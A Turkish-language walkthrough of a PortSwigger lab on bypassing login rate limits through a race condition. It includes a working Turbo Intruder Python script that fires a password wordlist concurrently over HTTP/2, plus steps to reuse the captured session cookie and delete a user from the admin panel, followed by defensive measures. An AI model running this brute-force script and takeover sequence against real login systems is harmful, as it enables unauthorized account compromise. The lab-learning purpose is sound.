# Lab: Bypassing Rate Limits via Race Conditions

**URL:** https://portswigger.net/web-security/race-conditions/lab-race-conditions-bypassing-rate-limits

---

## 📋 Özet

Bu laboratuvarında, **race condition** zafiyeti kullanarak brute-force saldırılarına karşı uygulanan hız sınırlandırmasını (rate limiting) bypass ettim. Portswigger'ın Turbo eklentisini kullanarak, birden fazla giriş isteğini eş zamanlı olarak göndererek, Carlos kullanıcısının şifresini bulup hesabını kontrol altına aldım.

---

## 🔍 Güvenlik Açığının Analizi

### Zafiyetin Türü
**Rate Limit Bypass via Race Condition**: Sunucunun hız sınırlandırma mekanizmasını, eş zamanlı istekler aracılığıyla bypass etme.

### Sorun Nedir?

1. **Brute-Force Koruması Yetersiz**: 
   - Sitede başarısız giriş denemelerinden sonra, belirli bir süre için hesaba erişimi engelleyen bir sistem vardır
   - Ancak bu sistem eş zamanlı isteklere karşı savunmasız

2. **Race Condition Açığı**:
   - Sunucu, hız sınırını kontrol etmek için istekleri sıra ile işlerken, eş zamanlı istekler gönderildiğinde
   - Tüm istekler hız sınırı kontrolünü **aynı anda** geçerek işlenir
   - Böylece normalde engellenecek istekler başarılı şekilde sunucuya ulaşır

3. **HTTP/2 Single-Packet Attack Avantajı**:
   - HTTP/2'nin tek pakette birden fazla stream göndermesi özelliği
   - Bu, sunucunun rate limit kontrolünü tamamen bypass etmeyi mümkün kılar

---

## ⚙️ İstismar Yöntemi

### Teknik Adımlar

#### 1. İstek Yakalama ve Turbo Eklentisine Gönderme
- Login isteğini (POST) Burp Suite'te yakalayın
- İsteği **Turbo** eklentisine gönderin
- Turbo, intruder'dan çok daha hızlı eş zamanlı istekler gönderebilir

#### 2. Python Kodunu Hazırlama

**Turbo'nun Örnek Kodundan Başlangıç:**
- Turbo açıldığında karşınıza çeşitli kod örnekleri çıkar
- `examples/race-single-packet-attack.py` seçeneğini kullanın
- Fakat bu kod varsayılan haliyle yeterli değildir, modifikasyon gerekir

#### 3. Kod Modifikasyonu

**Eski Kod (Yeterli Değil):**
```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           engine=Engine.BURP2
                           )
    
    for i in range(20):
        engine.queue(target.req, gate='race1')
    
    engine.openGate('race1')

def handleResponse(req, interesting):
    table.add(req)
```

**Yeni Kod (Kelime Listesi İle):**
```python
def queueRequests(target, wordlists):
    # HTTP/2 single-packet attack kullanarak eş zamanlı istekler gönder
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           engine=Engine.BURP2
                           )
    
    # Clipboard'dan kelime listesini al
    passwords = wordlists.clipboard
    
    # Her şifre için login isteği ekle
    # 'gate' parametresi, openGate() çağrılana kadar isteği bekletir
    for password in passwords:
        engine.queue(target.req, password, gate='1')
    
    # Tüm istekleri aynı anda gönder
    engine.openGate('1')

def handleResponse(req, interesting):
    table.add(req)
```

**Önemli Değişiklikler:**
- `passwords = wordlists.clipboard` → Clipboard'dan kelime listesini alır
- `for password in passwords:` → Her şifre için isteği sıraya ekler
- Sunucu rate limit kontrol etmeden tüm istekler aynı anda ulaşır

#### 4. İstek Şablonunu Hazırlama
- Username parametresini `carlos` olarak ayarlayın
- Password parametresini `%s` olarak değiştirin (Turbo otomatik olarak wordlist'teki değerleri yerleştirir)

#### 5. Timing Bloku Almanız Gerekli
- Saldırıya başlamadan **ÖNCE** bir timing bloku alın
- Bu, sunucunun yanıt sürelerini ölçmek için önemlidir

#### 6. Saldırı Çalıştırma
```
1. Attack butonuna basın
2. Dönen paketleri inceleyerek 302 (Redirect) durum kodunu arayın
3. 302 yanıtı = Başarılı login (şifre bulundu!)
4. O yanıttan session cookie'sini alın
```

#### 7. Carlos Hesabını Kontrol Altına Alma
```
1. F12 ile Developer Tools'u açın
2. Application sekmesine gidin
3. Cookies bölümüne giderek bulduğunuz session'ı yapıştırın
4. /admin URLine gidin
5. Carlos kullanıcısını silin
```

---

## 🎯 Neden İşe Yaradı?

```
Normal Brute-Force (Rate Limit İle):
İstek 1 → Rate Limit Kontrolü → Geç
İstek 2 → BLOCKED (Çok hızlı)
İstek 3 → BLOCKED
...

Race Condition (Eş Zamanlı):
İstek 1  ──┐
İstek 2  ──┼─→ Sunucu aynı anda işler
İstek 3  ──┼─→ Rate limit kontrolü yapılır
... (50+) ┘     Ama hepsi "başarısız" sayılmadığından
             hepsi başarılı şekilde işlenir!

Result: Şifre bulundu! ✓
```

---

## ✅ Sonuç

- **Başarı Durumu**: ✅ Laboratuvar tamamlandı
- **Bypass Başarısı**: Rate limit mekanizması başarılı şekilde bypass edildi
- **Hesap Kontrolü**: Carlos hesabı başarılı şekilde ele geçirildi
- **Admin Aksiyonu**: Carlos kullanıcısı admin panelinden silindi

### Temel Çıkartımlar

1. **Rate Limiting Tek Başına Yeterli Değil**: Eş zamanlı isteklere karşı koruma sağlamaz
2. **HTTP/2 Avantajı**: Single-packet attack'ler rate limiting'i bypass edebilir
3. **Timing Saldırıları Güçlüdür**: Sunucu yanıt sürelerini ölçerek kontrol mekanizmaları bypass edilebilir

---

## 🛡️ Savunma Mekanizmaları

Benzer açıkları önlemek için:

- ✅ **Token-based Rate Limiting**: Çok istekli bir session/token'ı hemen throttle et
- ✅ **Cumulative Delays**: Başarısız denemeler için kümülatif bekleme süresi ekle
- ✅ **Distributed Rate Limiting**: Eş zamanlı istekleri fark etmek için merkezi rate limiting
- ✅ **Account Locking**: Belirli sayıda başarısız denemeden sonra kalıcı kilit
- ✅ **CAPTCHA**: Şüpheli aktivitelerde CAPTCHA doğrulaması
- ✅ **Concurrent Connection Limits**: Aynı IP'den eş zamanlı bağlantı sayısını sınırla

---

## 📌 Kullanılan Araçlar

- **Burp Suite Professional**: Request interception ve Turbo extension
- **Turbo Extension**: HTTP/2 single-packet race condition saldırıları
- **Python Scripting**: Custom attack automation

